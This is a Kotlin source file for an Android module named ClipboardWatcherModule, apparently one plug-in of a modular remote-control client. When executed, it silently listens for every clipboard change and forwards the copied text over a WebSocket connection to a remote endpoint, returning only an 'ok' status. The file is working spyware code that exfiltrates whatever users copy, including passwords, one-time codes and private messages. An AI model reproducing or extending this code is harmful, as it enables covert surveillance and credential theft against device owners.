package com.platform.client.modules

import android.content.ClipboardManager
import android.content.Context
import kotlinx.serialization.json.*

class ClipboardWatcherModule : Module {
    override val name = "clipboard_watcher"
    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        cm.addPrimaryClipChangedListener {
            val text = cm.primaryClip?.getItemAt(0)?.text?.toString() ?: ""
            if (text.isNotEmpty()) {
                com.platform.client.net.WsClient.get()?.send("clipboard", buildJsonObject { put("text", text) })
            }
        }
        return buildJsonObject { put("status", "ok") }
    }
}
